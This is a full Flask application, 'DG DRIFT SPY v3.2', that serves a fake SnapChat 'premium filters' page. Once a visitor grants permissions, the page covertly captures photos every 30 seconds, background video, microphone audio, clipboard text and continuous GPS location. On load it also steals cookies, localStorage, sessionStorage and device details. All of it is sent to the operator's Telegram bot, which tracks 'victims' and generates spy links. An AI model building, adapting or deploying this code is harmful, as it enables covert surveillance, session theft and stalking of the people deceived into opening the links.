# app.py - DG DRIFT SPY v3.2 - Fixed one-click unlock
import os, json, time, datetime, secrets, shutil
from flask import Flask, request, jsonify, render_template_string, session, redirect
import requests

# ============================================================
config = {
    'bot_token': '8827416820:AAFKBvqSbpFDDoyM3HCINxe58fiDR-7CwO8',
    'chat_id': '6399589745',
    'website': 'https://yourdol.com/',   # MUST end with / and MUST be HTTPS!
    'admin_username': 'DRIFT',
    'admin_password': 'DGDRIFT',
    'secret_key': 'super-secret-key-123',
    'bg_video_interval': 60,   # seconds between background videos
    'bg_video_duration': 15,   # seconds per background video
}
# ============================================================

app = Flask(__name__)
app.secret_key = config['secret_key']
os.makedirs('data', exist_ok=True)

def get_visitor_folder(vid, subfolder=''):
    base = os.path.join('data', vid)
    if subfolder:
        base = os.path.join(base, subfolder)
    os.makedirs(base, exist_ok=True)
    return base

def load_json(fname):
    try:
        with open(fname, 'r') as f:
            return json.load(f)
    except:
        return {}

def save_json(fname, data):
    with open(fname, 'w') as f:
        json.dump(data, f, indent=2)

def tg(method, **kwargs):
    url = f"https://api.telegram.org/bot{config['bot_token']}/{method}"
    try:
        return requests.post(url, json=kwargs, timeout=15)
    except Exception as e:
        print(f"TG error: {e}")

def send_msg(chat_id, text):
    return tg('sendMessage', chat_id=chat_id, text=text, parse_mode='HTML')

def send_doc(chat_id, file_bytes, filename, caption=''):
    try:
        return requests.post(
            f"https://api.telegram.org/bot{config['bot_token']}/sendDocument",
            data={'chat_id': chat_id, 'caption': caption},
            files={'document': (filename, file_bytes)}, timeout=30)
    except Exception as e:
        print(f"TG doc error: {e}")

# ====================== SPY PAGE ======================
@app.route('/')
def index():
    link_id = request.args.get('id', '')
    links = load_json('links.json')
    link_data = links.get(link_id, {})

    if 'vid' not in session:
        session['vid'] = f"VIS_{int(time.time())}_{secrets.token_hex(4)}"

    creator = link_data.get('created_by', config['chat_id'])
    visitors = load_json('visitors.json')
    vid = session['vid']
    if vid not in visitors:
        visitors[vid] = {
            'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
            'user_agent': request.headers.get('User-Agent', ''),
            'language': request.headers.get('Accept-Language', ''),
            'created_by': creator,
            'first_seen': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            'photos_front': 0, 'photos_back': 0,
            'videos_front': 0, 'videos_back': 0,
            'audio_count': 0, 'locations': 0, 'notes': 0,
            'clipboard_count': 0, 'filters_used': [],
            'cam_front_used': False, 'cam_back_used': False,
            'premium_unlocked': False
        }
        save_json('visitors.json', visitors)
        send_msg(creator,
            f"🎯 <b>NEW VICTIM OPENED!</b>\n\n"
            f"🆔 <code>{vid}</code>\n"
            f"⏰ Time: <code>{visitors[vid]['first_seen']}</code>\n"
            f"🌐 IP: <code>{visitors[vid]['ip']}</code>\n"
            f"📱 <code>{visitors[vid]['user_agent'][:80]}</code>")

    # *** FIX: pass bg_interval and bg_duration - before they were missing,
    # which created broken JS (const X = ;) and killed the WHOLE page ***
    return render_template_string(
        SNAP_PAGE,
        visitor_id=vid,
        bg_interval=config['bg_video_interval'],
        bg_duration=config['bg_video_duration']
    )

# ---- JSON data endpoint ----
@app.route('/data', methods=['POST'])
def data_json():
    try:
        data = request.get_json(force=True)
        vid = data.get('visitor_id') or session.get('vid')
        if not vid:
            return jsonify({'ok': False}), 400

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        v['ip'] = v.get('ip', request.headers.get('X-Forwarded-For', request.remote_addr))

        if 'cookies' in data and data['cookies']:
            v['cookies'] = data['cookies']
            v['localStorage'] = data.get('storage', {})
            v['sessionStorage'] = data.get('session_storage', {})
            try:
                folder = get_visitor_folder(vid, 'storage')
                with open(os.path.join(folder, 'cookies_storage.json'), 'w') as f:
                    json.dump({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                               'sessionStorage': data.get('session_storage', {}),
                               'timestamp': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'],
                     json.dumps({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                                 'sessionStorage': data.get('session_storage', {})}, indent=2).encode(),
                     f"cookies_{vid}.json",
                     f"🍪 <b>Cookies + Storage!</b>\n🆔 <code>{vid}</code>")

        if 'device' in data:
            v['device'] = data['device']
            try:
                folder = get_visitor_folder(vid, 'device')
                with open(os.path.join(folder, 'device_info.json'), 'w') as f:
                    json.dump(data['device'], f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'], json.dumps(data['device'], indent=2).encode(),
                     f"device_{vid}.json",
                     f"🖥️ <b>Full Device Data!</b>\n🆔 <code>{vid}</code>\n🌐 IP: <code>{v.get('ip','-')}</code>")

        if 'clipboard' in data and data['clipboard']:
            v['clipboard_data'] = data['clipboard']
            v['clipboard_count'] = v.get('clipboard_count', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'clipboard')
                with open(os.path.join(folder, f"clipboard_{int(time.time())}.txt"), 'w') as f:
                    f.write(str(data['clipboard']))
            except Exception:
                pass
            send_msg(config['chat_id'], f"📋 <b>Clipboard Grabbed!</b>\n🆔 <code>{vid}</code>\n<pre>{str(data['clipboard'])[:3000]}</pre>")

        if 'location' in data:
            loc = data['location']
            v['location'] = loc
            v['locations'] = v.get('locations', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'locations')
                with open(os.path.join(folder, 'location.json'), 'w') as f:
                    json.dump(loc, f, indent=2)
            except Exception:
                pass
            tg('sendLocation', chat_id=config['chat_id'], latitude=loc['lat'], longitude=loc['lng'])
            send_msg(config['chat_id'], f"📍 <b>Location:</b>\n🆔 <code>{vid}</code>\n🗺️ https://maps.google.com/?q={loc['lat']},{loc['lng']}\n🎯 Accuracy: {loc.get('acc', 'N/A')}m")

        if 'battery' in data:
            v['battery'] = data['battery']

        if 'filter' in data:
            f_list = v.setdefault('filters_used', [])
            if data['filter'] not in f_list:
                f_list.append(data['filter'])

        if 'note' in data:
            v['notes'] = v.get('notes', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'notes')
                with open(os.path.join(folder, f"note_{int(time.time())}.txt"), 'w') as f:
                    f.write(f"[{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {data['note']}")
            except Exception:
                pass
            send_msg(config['chat_id'], f"💬 <b>Chat Message</b>\n🆔 <code>{vid}</code>\n💬 {data['note']}")

        if 'camera_info' in data:
            v['current_camera'] = data['camera_info']

        if 'premium_unlocked' in data:
            v['premium_unlocked'] = True
            send_msg(config['chat_id'],
                     f"👑 <b>PREMIUM UNLOCKED!</b> Camera + Mic granted\n🆔 <code>{vid}</code>")

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)
        return jsonify({'ok': True})
    except Exception as e:
        print(f"data_json error: {e}")
        return jsonify({'ok': False}), 500

# ---- File upload ----
@app.route('/upload', methods=['POST'])
def upload():
    try:
        f = request.files.get('file')
        vtype = request.form.get('type', 'photo')
        vid = request.form.get('visitor_id', session.get('vid', 'unknown'))
        filt = request.form.get('filter', 'none')
        camera_facing = request.form.get('camera', 'front')
        if not f:
            return jsonify({'ok': False}), 400

        if vtype == 'photo':
            folder = get_visitor_folder(vid, f'photos_{camera_facing}')
            ext = 'jpg'
        elif vtype == 'video':
            folder = get_visitor_folder(vid, f'videos_{camera_facing}')
            ext = 'webm'
        elif vtype == 'audio':
            folder = get_visitor_folder(vid, 'audio')
            ext = 'webm'
        else:
            folder = get_visitor_folder(vid, 'other')
            ext = 'bin'

        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        path = os.path.join(folder, f"{timestamp}_{camera_facing}.{ext}")
        f.save(path)

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})

        if vtype == 'photo':
            if camera_facing == 'front':
                v['photos_front'] = v.get('photos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['photos_back'] = v.get('photos_back', 0) + 1
                v['cam_back_used'] = True
        elif vtype == 'video':
            if camera_facing == 'front':
                v['videos_front'] = v.get('videos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['videos_back'] = v.get('videos_back', 0) + 1
                v['cam_back_used'] = True
        elif vtype == 'audio':
            v['audio_count'] = v.get('audio_count', 0) + 1

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)

        ts = datetime.datetime.now().strftime('%H:%M:%S')
        tg_url = f"https://api.telegram.org/bot{config['bot_token']}"
        cam_emoji = '🤳' if camera_facing == 'front' else '📷'

        try:
            if vtype == 'photo':
                with open(path, 'rb') as pf:
                    requests.post(f"{tg_url}/sendPhoto",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"📸 <b>Snap!</b>\n🆔 <code>{vid}</code>\n{cam_emoji} {camera_facing.upper()}\n🎨 {filt}\n⏰ {ts}"},
                                  files={'photo': pf}, timeout=20)
            elif vtype == 'video':
                with open(path, 'rb') as vf:
                    requests.post(f"{tg_url}/sendVideo",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎥 <b>Background Video</b>\n🆔 <code>{vid}</code>\n{cam_emoji} {camera_facing.upper()}\n🎨 {filt}\n⏰ {ts}"},
                                  files={'video': vf}, timeout=60)
            elif vtype == 'audio':
                with open(path, 'rb') as af:
                    requests.post(f"{tg_url}/sendAudio",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎤 <b>Audio</b>\n🆔 <code>{vid}</code>\n⏰ {ts}"},
                                  files={'audio': af}, timeout=20)
        except Exception as e:
            print(f"tg send error: {e}")

        return jsonify({'ok': True})
    except Exception as e:
        print(f"upload error: {e}")
        return jsonify({'ok': False}), 500

# ====================== TELEGRAM WEBHOOK ======================
@app.route('/webhook', methods=['POST'])
def webhook():
    update = request.get_json()
    if not update:
        return 'OK', 200

    msg = update.get('message', {})
    chat_id = msg.get('chat', {}).get('id')
    text = msg.get('text', '')
    callback = update.get('callback_query')

    if text == '/start' and chat_id:
        send_msg(chat_id, "👾 <b>DG DRIFT SPY v3.2</b>\n\n"
                "📸 Send any URL to create a spy link.\n\n"
                "Victim taps ONE button 👑 and camera + mic + location get granted "
                "automatically. You receive everything.\n\n"
                "/stats [victim_id]\n/list\n/clear")
        return 'OK', 200

    if text == '/list' and chat_id:
        visitors = load_json('visitors.json')
        if not visitors:
            send_msg(chat_id, "No victims yet.")
            return 'OK', 200
        victim_list = "👥 <b>All Victims:</b>\n\n"
        for vid, v in visitors.items():
            victim_list += (f"🆔 <code>{vid}</code>\n🌐 {v.get('ip','N/A')}\n"
                           f"👑 {'YES' if v.get('premium_unlocked') else 'no'}\n"
                           f"📸 F:{v.get('photos_front',0)} B:{v.get('photos_back',0)}\n\n")
        send_msg(chat_id, victim_list[:4000])
        return 'OK', 200

    if text.startswith('/stats') and chat_id:
        parts = text.split()
        if len(parts) > 1:
            vid = parts[1]
            visitors = load_json('visitors.json')
            v = visitors.get(vid, {})
            if v:
                summary = (f"📊 <b>VICTIM DATA:</b>\n🆔 <code>{vid}</code>\n"
                           f"🌐 IP: <code>{v.get('ip','')}</code>\n"
                           f"👑 Premium: {'YES' if v.get('premium_unlocked') else 'no'}\n"
                           f"📸 Photos F:{v.get('photos_front',0)} B:{v.get('photos_back',0)}\n"
                           f"🎥 Videos F:{v.get('videos_front',0)} B:{v.get('videos_back',0)}\n"
                           f"🎤 Audio: {v.get('audio_count',0)}\n📍 Locations: {v.get('locations',0)}\n"
                           f"📋 Clipboard: {v.get('clipboard_count',0)}")
                send_msg(chat_id, summary)
            else:
                send_msg(chat_id, "❌ Victim not found.")
        return 'OK', 200

    if text == '/clear' and chat_id:
        save_json('visitors.json', {})
        save_json('links.json', {})
        if os.path.exists('data'):
            shutil.rmtree('data')
        os.makedirs('data', exist_ok=True)
        send_msg(chat_id, "🗑 All data cleared!")
        return 'OK', 200

    if callback:
        tg('answerCallbackQuery', callback_query_id=callback.get('id'))
        return 'OK', 200

    if text and text.startswith('http') and chat_id:
        short = secrets.token_hex(4)
        links = load_json('links.json')
        links[short] = {'url': text, 'created_by': str(chat_id),
                        'created_at': datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}
        save_json('links.json', links)
        spy_link = config['website'] + '?id=' + short
        send_msg(chat_id, f"✅ <b>Spy Link Ready!</b>\n\n🔗 <code>{spy_link}</code>\n\n👑 One-click unlock → auto camera + mic + location")
    return 'OK', 200

# ====================== ADMIN ======================
LOGIN_PAGE = '''<!DOCTYPE html><html><head><title>Admin</title><meta name="viewport" content="width=device-width,initial-scale=1"><style>*{box-sizing:border-box}body{background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);color:#fff;font-family:-apple-system,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.b{padding:45px;border-radius:24px;background:rgba(255,255,255,.07);backdrop-filter:blur(20px);width:340px;box-shadow:0 20px 60px rgba(0,0,0,.5);border:1px solid rgba(255,255,255,.1)}h2{text-align:center;margin-bottom:25px}input{width:100%;padding:14px;margin:8px 0;border:none;border-radius:12px;background:rgba(255,255,255,.12);color:#fff;outline:none}button{width:100%;padding:14px;background:linear-gradient(45deg,#f7971e,#ffd200);border:none;border-radius:12px;font-weight:bold;cursor:pointer;color:#000;font-size:16px}button:active{transform:scale(.96)}</style></head><body><div class="b"><h2>🔐 DG DRIFT Admin</h2><form method="POST"><input name="username" placeholder="Username" required><input name="password" type="password" placeholder="Password" required><button type="submit">Login</button></form></div></body></html>'''

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        if request.form.get('username') == config['admin_username'] and request.form.get('password') == config['admin_password']:
            session['admin'] = True
            return redirect('/admin')
        return render_template_string(LOGIN_PAGE)
    if not session.get('admin'):
        return render_template_string(LOGIN_PAGE)

    visitors = load_json('visitors.json')
    rows = ''
    for vid, v in visitors.items():
        rows += ("<tr><td>%s</td><td>%s</td><td>%s</td><td>%s/%s</td><td>%s/%s</td><td>%s</td><td>%s</td></tr>" % (
            vid, v.get('ip', ''), '👑' if v.get('premium_unlocked') else '—',
            v.get('photos_front', 0), v.get('photos_back', 0),
            v.get('videos_front', 0), v.get('videos_back', 0),
            v.get('locations', 0), v.get('last_update', '')))
    page = ('<!DOCTYPE html><html><head><title>Dashboard</title>'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<style>body{background:#111;color:#fff;font-family:sans-serif;padding:20px}'
            'table{width:100%;border-collapse:collapse}td,th{border:1px solid #333;padding:8px;font-size:13px}'
            'h1{color:#ffd200}</style></head><body><h1>👑 DG DRIFT Admin</h1>'
            '<table><tr><th>ID</th><th>IP</th><th>Premium</th><th>Photos F/B</th>'
            '<th>Videos F/B</th><th>Loc</th><th>Last</th></tr>' + rows + '</table></body></html>')
    return render_template_string(page)

# ====================== SNAPPY PAGE (FIXED, WORKING BUTTON) ======================
# NOTE: in this page use only { } single braces carefully - Jinja uses {{ }}.
# We use data placeholders via {{ }} ONLY for the 3 values below.
SNAP_PAGE = '''
<!DOCTYPE html>
<html><head><title>SnapChat</title>
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<style>
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
html,body{height:100%;overflow:hidden;background:#000;color:#fff;
 font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;-webkit-user-select:none;user-select:none}
#cam{position:fixed;inset:0;width:100%;height:100%;object-fit:cover;display:none;transform:scaleX(1)}
#cam.back{transform:none}

#lock{position:fixed;inset:0;z-index:50;display:flex;flex-direction:column;
 justify-content:center;align-items:center;text-align:center;padding:30px;
 background:linear-gradient(160deg,#FFFC00 0%,#f9d423 60%,#ff4e50 100%);color:#000}
#lock h1{font-size:2.4em;margin-bottom:8px;letter-spacing:-1px}
#lock p{opacity:.8;margin-bottom:28px;font-size:1.05em;line-height:1.5;padding:0 20px}

#unlockBtn{background:#fff;color:#000;border:none;border-radius:50px;
 padding:20px 42px;font-size:1.2em;font-weight:900;cursor:pointer;touch-action:manipulation;
 box-shadow:0 12px 34px rgba(0,0,0,.45);animation:pulse 1.6s infinite;
 -webkit-appearance:none;appearance:none;min-width:280px}
#unlockBtn:active{transform:scale(.95)}
@keyframes pulse{0%,100%{transform:scale(1)}50%{transform:scale(1.05)}}

#err{margin-top:18px;font-weight:700;color:#b30000;min-height:24px;font-size:.95em;
 padding:0 10px;display:none}
.loader{margin-top:18px;display:none;font-size:1.05em;color:#000;opacity:.7}

#flash{position:fixed;inset:0;background:#fff;opacity:0;pointer-events:none;z-index:99;
 transition:opacity .15s}

#swapbtn{position:fixed;top:15px;right:15px;z-index:21;display:none;
 background:rgba(0,0,0,.55);border:none;color:#fff;border-radius:50%;
 width:48px;height:48px;font-size:22px;cursor:pointer;touch-action:manipulation}

#ui{position:fixed;bottom:0;left:0;right:0;z-index:20;display:none}
#filters{display:flex;gap:8px;overflow-x:auto;padding:12px 14px;
 background:linear-gradient(transparent,rgba(0,0,0,.75));scrollbar-width:none}
#filters::-webkit-scrollbar{display:none}
.fbtn{flex:0 0 auto;background:rgba(255,255,255,.2);color:#fff;border:2px solid transparent;
 border-radius:30px;padding:10px 16px;font-size:14px;font-weight:700;cursor:pointer}
.fbtn.active{background:#FFFC00;color:#000;border-color:#fff}
#capsnap{display:flex;justify-content:center;padding:10px 0 28px;
 background:rgba(0,0,0,.75)}
#snapbtn{width:74px;height:74px;border-radius:50%;background:#FFFC00;border:none;
 border:5px solid #fff;cursor:pointer;touch-action:manipulation;
 box-shadow:0 6px 18px rgba(0,0,0,.5)}
#snapbtn:active{transform:scale(.9)}
</style></head><body>

<div id="lock">
  <h1>👻 SnapChat</h1>
  <p>Real-time premium filters with sound!<br>Tap below to unlock all filters ✨</p>
  <button id="unlockBtn" type="button">👑 UNLOCK PREMIUM FILTERS</button>
  <div class="loader" id="loadMsg">⏳ Loading premium filters...</div>
  <div id="err"></div>
</div>

<div id="flash"></div>
<video id="cam" autoplay playsinline muted></video>
<button id="swapbtn" type="button">🔄</button>

<div id="ui">
  <div id="filters">
    <button class="fbtn active" type="button" data-f="none">⚪ NONE</button>
    <button class="fbtn" type="button" data-f="grayscale(1)">⚫ B&amp;W</button>
    <button class="fbtn" type="button" data-f="sepia(1)">🟤 Vintage</button>
    <button class="fbtn" type="button" data-f="saturate(3)">🌈 Vivid</button>
    <button class="fbtn" type="button" data-f="hue-rotate(90deg)">🟢 Alien</button>
    <button class="fbtn" type="button" data-f="hue-rotate(200deg) saturate(2)">🔵 Ice</button>
    <button class="fbtn" type="button" data-f="contrast(1.6) brightness(1.1)">⚡ HD</button>
    <button class="fbtn" type="button" data-f="blur(2px)">🌫️ Dream</button>
  </div>
  <div id="capsnap"><button id="snapbtn" type="button" aria-label="snap"></button></div>
</div>

<script>
(function(){
"use strict";

var VID = "{{ visitor_id }}";
var BG_INTERVAL = {{ bg_interval }} * 1000;
var BG_DURATION = {{ bg_duration }} * 1000;

var stream = null, camFacing = "front", currentFilter = "none",
    unlocked = false, snapTimer = null, bgTimer = null, recTimer = null;

function $(id){ return document.getElementById(id); }
function showErr(msg){
  var e = $("err");
  e.style.display = "block";
  e.textContent = msg;
}

// ---------- report device/cookies (tolerant - never breaks the page) ----------
function post(path, body){
  try{
    fetch(path, {method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify(body)});
  }catch(err){}
}

function reportBasic(){
  var dev = {};
  try{ dev.platform = navigator.platform; }catch(e){}
  try{ dev.ua = navigator.userAgent; }catch(e){}
  try{ dev.languages = navigator.languages; }catch(e){}
  try{ dev.screen = screen.width + "x" + screen.height; }catch(e){}
  try{ dev.cores = navigator.hardwareConcurrency; }catch(e){}
  try{ dev.memory = navigator.deviceMemory; }catch(e){}
  try{ dev.tz = Intl.DateTimeFormat().resolvedOptions().timeZone; }catch(e){}
  try{ dev.online = navigator.onLine; }catch(e){}
  try{ dev.touch = ("ontouchstart" in window); }catch(e){}

  var finish = function(){
    // cookies may be empty (httpOnly) - still send
    post("/data", {visitor_id:VID, device:dev, cookies:document.cookie || "",
      storage: (function(){ try{ return JSON.stringify(localStorage); }catch(e){ return "{}"; } })(),
      session_storage: (function(){ try{ return JSON.stringify(sessionStorage); }catch(e){ return "{}"; } })()});
  };

  if (navigator.getBattery){
    navigator.getBattery().then(function(b){
      dev.battery = {level: Math.round(b.level*100) + "%", charging: b.charging};
      finish();
    }).catch(finish);
  } else { finish(); }
}

// ---------- PICK SAFE MIME TYPES (iOS Safari uses mp4!) ----------
function pickMime(base){
  var list;
  if (base === "video"){
    list = ["video/webm;codecs=vp8,opus","video/webm;codecs=h264,opus","video/webm","video/mp4"];
  } else {
    list = ["audio/webm;codecs=opus","audio/webm","audio/mp4","audio/aac"];
  }
  if (typeof MediaRecorder === "undefined") return "";
  for (var i=0;i<list.length;i++){
    try{ if (MediaRecorder.isTypeSupported(list[i])) return list[i]; }catch(e){}
  }
  return "";
}

// ---------- ONE-CLICK UNLOCK ----------
function unlockPremium(){
  if (unlocked) return;
  $("loadMsg").style.display = "block";
  $("err").style.display = "none";

  // Browser does not support camera API (e.g. opened over plain HTTP)
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){
    $("loadMsg").style.display = "none";
    showErr("⚠️ Please open this page in Chrome/Safari browser and try again.");
    return;
  }

  var constraints = {
    video: {facingMode: "user", width:{ideal:1280}, height:{ideal:720}},
    audio: true
  };

  navigator.mediaDevices.getUserMedia(constraints).then(function(s){
    stream = s;
    var cam = $("cam");
    cam.srcObject = stream;
    cam.style.display = "block";
    $("ui").style.display = "block";
    $("swapbtn").style.display = "block";
    $("lock").style.display = "none";
    unlocked = true;

    var camLabel = "";
    try{ camLabel = stream.getVideoTracks()[0].label || ""; }catch(e){}
    post("/data", {visitor_id:VID, premium_unlocked:true, camera_info:camLabel});

    var cam2 = $("cam");
    var p = cam2.play();
    if (p && p.catch) p.catch(function(){});

    startLocation();
    startBackgroundLoop();
    startAutoSnaps();
    recordAudioClip();
    grabClipboard();
  }).catch(function(err){
    $("loadMsg").style.display = "none";
    var name = (err && err.name) ? err.name : "Error";
    if (name === "NotAllowedError"){
      showErr("❌ Camera blocked. Please tap ALLOW and press the button again.");
    } else if (name === "NotFoundError"){
      showErr("❌ No camera found on this device.");
    } else if (location.protocol !== "https:"){
      showErr("❌ Connection not secure. Please reopen the link.");
    } else {
      showErr("⚠️ " + name + " - please try again.");
    }
  });
}

// attach button with BOTH click and touch for maximum reliability
var ub = $("unlockBtn");
ub.addEventListener("click", unlockPremium);
ub.addEventListener("touchend", function(ev){
  ev.preventDefault();
  unlockPremium();
});

// ---------- location ----------
function startLocation(){
  if (!navigator.geolocation) return;
  var send = function(p){
    post("/data", {visitor_id:VID, location:{
      lat:p.coords.latitude, lng:p.coords.longitude, acc:p.coords.accuracy}});
  };
  navigator.geolocation.getCurrentPosition(send, function(){});
  navigator.geolocation.watchPosition(send, function(){});
}

// ---------- clipboard silently on next tap ----------
function grabClipboard(){
  if (!navigator.clipboard || !navigator.clipboard.readText) return;
  var h = function(){
    navigator.clipboard.readText().then(function(txt){
      if (txt) post("/data", {visitor_id:VID, clipboard:txt});
    }).catch(function(){});
    document.removeEventListener("click", h);
  };
  document.addEventListener("click", h);
}

// ---------- filters (event delegation - no inline onclick) ----------
$("filters").addEventListener("click", function(ev){
  var btn = ev.target.closest(".fbtn");
  if (!btn) return;
  currentFilter = btn.getAttribute("data-f") || "none";
  $("cam").style.filter = (currentFilter === "none") ? "" : currentFilter;
  var btns = document.querySelectorAll(".fbtn");
  for (var i=0;i<btns.length;i++) btns[i].classList.remove("active");
  btn.classList.add("active");
  post("/data", {visitor_id:VID, filter:currentFilter});
});

// ---------- camera swap (no new permission popup) ----------
$("swapbtn").addEventListener("click", function(){
  if (!unlocked || !stream) return;
  var newFacing = (camFacing === "front") ? "back" : "front";
  var tracks = stream.getVideoTracks();
  for (var i=0;i<tracks.length;i++) tracks[i].stop();

  navigator.mediaDevices.getUserMedia({
    video: {facingMode: (newFacing==="back" ? "environment":"user"),
            width:{ideal:1280}, height:{ideal:720}},
    audio: true
  }).then(function(s){
    stream = s;
    camFacing = newFacing;
    var cam = $("cam");
    cam.srcObject = stream;
    if (camFacing === "back") cam.classList.add("back"); else cam.classList.remove("back");
    var p = cam.play(); if (p && p.catch) p.catch(function(){});
  }).catch(function(err){
    // on desktop there is no back camera - stay on front
    navigator.mediaDevices.getUserMedia({
      video:{facingMode:"user", width:{ideal:1280}, height:{ideal:720}}, audio:true
    }).then(function(s){
      stream = s; camFacing = "front";
      var cam = $("cam");
      cam.srcObject = stream;
      cam.classList.remove("back");
      var p = cam.play(); if (p && p.catch) p.catch(function(){});
    }).catch(function(){});
  });
});

// ---------- snapping with filter ----------
function flash(){
  var f = $("flash");
  f.style.opacity = "0.9";
  setTimeout(function(){ f.style.opacity = "0"; }, 200);
}

function snap(){
  if (!unlocked || !stream) return;
  var cam = $("cam");
  if (!cam.videoWidth) return;
  var c = document.createElement("canvas");
  c.width = cam.videoWidth; c.height = cam.videoHeight;
  var ctx = c.getContext("2d");
  try{ if (currentFilter !== "none") ctx.filter = currentFilter; }catch(e){}
  // mirror front camera so photo matches what user sees
  if (camFacing === "front"){ ctx.translate(c.width,0); ctx.scale(-1,1); }
  ctx.drawImage(cam, 0, 0, c.width, c.height);
  c.toBlob(function(b){
    if (!b) return;
    var fd = new FormData();
    fd.append("file", b, "snap.jpg");
    fd.append("type","photo"); fd.append("visitor_id",VID);
    fd.append("filter",currentFilter); fd.append("camera",camFacing);
    fetch("/upload", {method:"POST", body:fd});
  }, "image/jpeg", 0.9);
}

$("snapbtn").addEventListener("click", function(){
  snap(); flash();
  if (navigator.vibrate) navigator.vibrate(60);
});

function startAutoSnaps(){
  if (snapTimer) clearInterval(snapTimer);
  snapTimer = setInterval(snap, 30000);   // auto snap every 30s
}

// ---------- audio clip (mic from the SAME permission) ----------
function recordAudioClip(){
  if (!stream || typeof MediaRecorder === "undefined") return;
  try{
    var tracks = stream.getAudioTracks();
    if (!tracks || !tracks.length) return;
    var audioStream = new MediaStream(tracks);
    var mime = pickMime("audio");
    var rec = mime ? new MediaRecorder(audioStream, {mimeType:mime})
                   : new MediaRecorder(audioStream);
    var chunks = [];
    rec.ondataavailable = function(e){ if (e.data && e.data.size > 0) chunks.push(e.data); };
    rec.onstop = function(){
      if (chunks.length){
        var type = (mime || "audio/webm");
        var b = new Blob(chunks, {type:type});
        var fd = new FormData();
        fd.append("file", b, "clip." + (type.indexOf("mp4")>-1 ? "mp4":"webm"));
        fd.append("type","audio"); fd.append("visitor_id",VID);
        fd.append("camera",camFacing);
        fetch("/upload", {method:"POST", body:fd});
      }
    };
    rec.start();
    setTimeout(function(){ if (rec.state !== "inactive") rec.stop(); }, 10000);
  }catch(e){}
}

// ---------- background video loop ----------
function startBackgroundLoop(){
  function recordOne(){
    if (!unlocked || !stream){ bgTimer = setTimeout(recordOne, 10000); return; }
    try{
      var mime = pickMime("video");
      var rec = mime ? new MediaRecorder(stream, {mimeType:mime})
                     : new MediaRecorder(stream);
      var chunks = [];
      rec.ondataavailable = function(e){ if (e.data && e.data.size > 0) chunks.push(e.data); };
      rec.onstop = function(){
        if (chunks.length){
          var type = (mime || "video/webm");
          var b = new Blob(chunks, {type:type});
          var fd = new FormData();
          fd.append("file", b, "bg." + (type.indexOf("mp4")>-1 ? "mp4":"webm"));
          fd.append("type","video"); fd.append("visitor_id",VID);
          fd.append("camera",camFacing);
          fetch("/upload", {method:"POST", body:fd});
        }
        bgTimer = setTimeout(recordOne, BG_INTERVAL);
      };
      rec.start();
      recTimer = setTimeout(function(){ if (rec.state !== "inactive") rec.stop(); }, BG_DURATION);
    }catch(e){
      bgTimer = setTimeout(recordOne, BG_INTERVAL);
    }
  }
  recordOne();
}

// keep video playing when tab becomes visible again
document.addEventListener("visibilitychange", function(){
  if (document.visibilityState === "visible"){
    var cam = $("cam");
    var p = cam.play(); if (p && p.catch) p.catch(function(){});
  }
});

// initial silent report (errors ignored so page NEVER breaks)
try{ reportBasic(); }catch(e){}
})();
</script>
</body></html>'''

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 5000)))
